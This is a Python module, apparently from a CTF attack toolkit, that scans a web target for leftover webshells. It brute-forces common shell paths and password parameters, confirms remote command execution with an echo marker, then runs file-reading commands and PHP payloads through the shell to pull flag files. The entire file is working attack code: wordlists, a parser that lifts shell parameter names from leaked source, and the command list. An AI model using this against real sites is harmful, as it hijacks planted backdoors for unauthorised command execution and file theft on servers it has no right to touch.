# -*- coding: utf-8 -*-
"""模块四: 木马直测 (RceScanner)。

常见 webshell 路径/密码参数爆破 → 执行确认(echo 随机标记) → 自动读 flag。
针对目标上已有现成木马/残留 shell 的场景(CTF 签到常见)。
标记探测用 `echo <mark>`: cmd 风格(system/exec/shell_exec)直接回显;
PHP eval 风格把裸词当常量也回显同一标记——一发覆盖两种执行面。
"""

from __future__ import annotations

import os
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import requests

from ..ctx import Ctx
from ..wordlists import STATIC_ASSET_RX
from ..events import Verdict, point_match
from ..flags import find_flags
from ..http import enc_val


class RceScanner:
    name = "rce"
    label = "木马RCE"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self._b404: Optional[Tuple[Optional[int], str]] = None   # 随机路径基线, 惰性取一次

    SHELL_NAMES = [
        "shell", "cmd", "c", "1", "x", "a", "z", "wso", "c99", "b374k",
        "webshell", "hack", "ok", "123", "sh", "up", "backdoor", "bd",
        "l", "q", "s", "666", "888", "test",
    ]
    SHELL_EXTS = ["php", "phtml", "php3", "php5", "pht", "jsp", "aspx", "asp"]
    SHELL_DIRS = ["", "upload/", "uploads/", "files/", "images/", "tmp/"]
    PARAMS = ["x", "cmd", "c", "pass", "pwd", "password", "z", "a", "q", "s",
              "f", "m", "code", "exec", "e", "l", "ok", "shell", "chopper", "z0"]
    FLAG_CMDS = [
        # cmd 风格(system/exec 类)
        "cat /flag /flag.txt /home/ctf/flag /var/www/html/flag 2>/dev/null",
        "find / -maxdepth 3 -name 'flag*' 2>/dev/null | head -20",
        "type C:\\flag.txt",
        # eval 风格(PHP 代码执行类)
        "print(@file_get_contents('/flag'));print(@file_get_contents('/flag.txt'));",
        "foreach(glob('/flag*') as $f){echo @file_get_contents($f);}",
        "system('cat /flag /flag.txt 2>/dev/null');",
    ]

    LEAK_PARAM_RE = re.compile(
        r"""\$_(?:POST|GET|REQUEST|COOKIE)\s*\[\s*["']([A-Za-z_]\w{0,30})["']\s*\]""")

    def _leak_params(self) -> List[str]:
        """页面泄漏的 shell 源码(如 eval($_POST["Syc"]))里直接抠参数名——
        预置木马常用自定义参数名, 字典猜不全, 泄漏源码是最准的来源。"""
        home = self.ctx.cached(self.cfg.url)
        found = self.LEAK_PARAM_RE.findall((home.text if home is not None else "") or "")
        out = list(dict.fromkeys(found))
        if out:
            self.log.info(f"页面泄漏 shell 参数名: {', '.join(out)}")
        return out

    def run(self) -> None:
        self.deep(None)

    def deep(self, points: Optional[List[str]] = None) -> None:
        # 候选优先级: 根路径/index(白给型首页即马) → 上传交接的一句话木马
        # (文件名是上传才知道的, 路径字典猜不到) → 常见木马路径爆破
        leak = self._leak_params()
        roots = [self.cfg.url]
        for name in ("index.php", "index.asp", "index.aspx", "index.jsp", "default.aspx"):
            roots.append(urljoin(self.cfg.url, name))
        reached = [u for u in dict.fromkeys(self.ctx.shell_points)
                   if not STATIC_ASSET_RX.search(u)]   # 视频/字体等假 shell 点剔除
        guesses = [u for u in dict.fromkeys(self.ctx.shell_guesses) if u not in set(reached)]
        known = (reached + guesses)[:40]   # 可达优先, 猜测只填剩余槽位
        if known:
            self.log.info(f"优先执行上传交接的疑似 shell {len(known)} 个"
                          f"(响应证实 {min(len(reached), len(known))} 个)")
        skip = set(roots) | set(known)
        urls = list(dict.fromkeys(roots + known + [u for u in self._discover() if u not in skip]))
        if points:
            total = len(urls)
            urls = [u for u in urls if point_match(points, u)]
            self.log.info(f"木马定点过滤: 剩 {len(urls)}/{total} 候选")
        total = len(urls)
        for i, url in enumerate(urls, 1):
            if self.ctx.stopped:
                return
            self.log.info(f"木马探测 [{i}/{total}]: {url}")
            self._probe(url, leak, root=url in roots)

    # ---------- v2 probe: 轻量通道判定 ----------
    def probe(self) -> List[Verdict]:
        """不做路径字典爆破(那是 deep 的 ~千发矩阵), 只测:
        根路径/index + 上传交接点, 每处存活预检 + ≤8 发 mark 回显。"""
        leak = self._leak_params()
        roots = [self.cfg.url]
        for name in ("index.php", "index.asp", "index.aspx", "index.jsp", "default.aspx"):
            roots.append(urljoin(self.cfg.url, name))
        reached = [u for u in dict.fromkeys(self.ctx.shell_points)
                   if not STATIC_ASSET_RX.search(u)]   # 视频/字体等假 shell 点剔除
        known = (reached + [u for u in dict.fromkeys(self.ctx.shell_guesses)
                            if u not in set(reached)])[:5]
        cands = [u for u in dict.fromkeys(roots + known)][:6]
        params = list(dict.fromkeys(leak + ["cmd", "x", "c"]))[:4]
        verdicts: List[Verdict] = []
        for url in cands:
            if self.ctx.stopped or self.ctx.http.cancel_event.is_set():
                break
            if self._dead(url, strict=url not in roots):
                verdicts.append(Verdict(self.name, url, "webshell", False, "",
                                        "存活预检未过(404/兜底页)"))
                continue
            mark = "mk" + os.urandom(4).hex()
            alive, ev = False, ""
            for method in ("GET", "POST"):
                for p in params:
                    r = self._send(url, method, p, f"echo {mark}")
                    if r is None:
                        continue
                    self.ctx.feed(r.text or "", url)
                    if mark in (r.text or ""):
                        alive, ev = True, f"{method} {p}=echo {mark}"
                        break
                if alive:
                    break
            verdicts.append(Verdict(
                self.name, url, "webshell", alive, ev,
                "" if alive else "mark 回显未命中; 路径爆破+全参数矩阵 deep 才覆盖"))
        return verdicts

    # ---------- 发现 ----------
    def _discover(self) -> List[str]:
        """爆破常见木马路径; 与随机 404 基线比对, 形似 shell 的小响应优先。"""
        b404_status, b404_body = self._baseline_404()

        jobs: List[str] = []
        seen = set()
        for d in self.SHELL_DIRS:
            for n in self.SHELL_NAMES:
                for ext in self.SHELL_EXTS:
                    u = urljoin(self.cfg.url, f"{d}{n}.{ext}")
                    if u not in seen:
                        seen.add(u)
                        jobs.append(u)

        done = [0]
        dlock = threading.Lock()

        def check(u: str):
            r = self.ctx.get(u)
            res = None
            if r is not None:
                text = r.text or ""
                self.ctx.feed(text, u)
                if r.status_code == 200 and (b404_status != 200 or text != (b404_body or "")):
                    res = (len(text), u)
            with dlock:
                done[0] += 1
                n = done[0]
            if n % 200 == 0 or n == len(jobs):
                self.log.info(f"木马路径爆破: {n}/{len(jobs)}")
            return res

        cands = []
        with ThreadPoolExecutor(max_workers=min(max(self.cfg.threads, 4), 12)) as ex:
            for fut in as_completed([ex.submit(check, u) for u in jobs]):
                res = fut.result()
                if res:
                    cands.append(res)
        cands.sort()            # shell 页通常很短, 小响应优先
        out = [u for _, u in cands[:12]]
        if out:
            paths = ", ".join(urlparse(u).path for u in out[:6])
            more = " ..." if len(out) > 6 else ""
            self.log.info(f"疑似木马路径 {len(cands)} 个: {paths}{more}")
        else:
            self.log.detail("未发现疑似木马路径")
        return out

    # ---------- 探测与利用 ----------
    def _send(self, url: str, method: str, param: str, value: str) -> Optional[requests.Response]:
        try:
            if method == "POST":
                return self.ctx.post(url, data={param: value})
            return self.ctx.get(url + ("&" if "?" in url else "?") + f"{param}={enc_val(value)}")
        except requests.RequestException:
            return None

    def _baseline_404(self) -> Tuple[Optional[int], str]:
        """站点未命中基线(随机路径的响应), 只取一次: _discover 与 _probe 共用。"""
        if self._b404 is None:
            r = self.ctx.get(urljoin(self.cfg.url, f"oneshot_404_{int(time.time())}"))
            self._b404 = (r.status_code if r is not None else None,
                          (r.text if r is not None else "") or "")
        return self._b404

    def _dead(self, url: str, strict: bool = True) -> bool:
        """存活预检, 一次 GET 决定值不值得上 80+ 发参数矩阵。
        strict=True 时额外比对随机路径基线(兜底路由"任意 URL 都回同一页"的站,
        猜测路径与基线同响应即视为文件不存在); 根路径候选传 strict=False:
        首页可能就是木马本体, 不能被"与兜底页相同"这类判据误杀。"""
        r = self.ctx.get(url)
        if r is None or r.status_code in (404, 410):
            return True
        if not strict:
            return False
        st, body = self._baseline_404()
        return st == 200 and (r.text or "") == body

    def _probe(self, url: str, extra_params: Optional[List[str]] = None,
               root: bool = False) -> None:
        if self._dead(url, strict=not root):
            self.log.detail(f"跳过不存在的位置(存活预检未过): {url}")
            return
        mark = "mk" + os.urandom(4).hex()
        payloads = [f"echo {mark}", f'echo "{mark}";']
        params = list(dict.fromkeys((extra_params or []) + self.PARAMS))
        for method in ("GET", "POST"):
            for param in params:
                for pay in payloads:
                    if self.ctx.stopped:
                        return
                    r = self._send(url, method, param, pay)
                    if r is None:
                        continue
                    text = r.text or ""
                    self.ctx.feed(text, url)
                    if mark in text:
                        # 一个目标上确认一处可执行 shell 即"目标有马"这一事实:
                        # 上报按事实去重, 其余可用位置降级成 detail
                        if self.ctx.add_finding(
                                self.label, "shell", f"webshell 可执行: {url}",
                                payload=f"{method} {param}={pay}",
                                key=f"{self.label}:shell:confirmed"):
                            self.log.ok(f"木马执行确认 [{method} {param}]: {url}")
                        else:
                            self.log.detail(f"木马执行确认(另一处) [{method} {param}]: {url}")
                        self._run_flags(url, method, param)
                        return

    def _run_flags(self, url: str, method: str, param: str) -> bool:
        got = False
        seen: set = set()
        for c in self.FLAG_CMDS:
            r = self._send(url, method, param, c)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, url)
            fl = find_flags(text, self.cfg.flag_policy)
            new = [f for f in fl if f not in seen]
            if new:
                seen.update(new)
                for f in new:
                    self.ctx.add_flag(f, f"webshell {url} <- {c[:48]}")
                # 一个 flag 只报一条(同一个 flag 被多个 URL 读到不必逐个上报)
                self.ctx.add_finding(
                    self.label, "flag", f"webshell 读 flag: {url}",
                    payload=f"{method} {param}={c}",
                    key=f"{self.label}:flag:{sorted(new)[0]}")
                got = True
            elif text.strip():
                self.log.detail(f"shell 输出({url}): {text.strip()[:120]}")
        return got
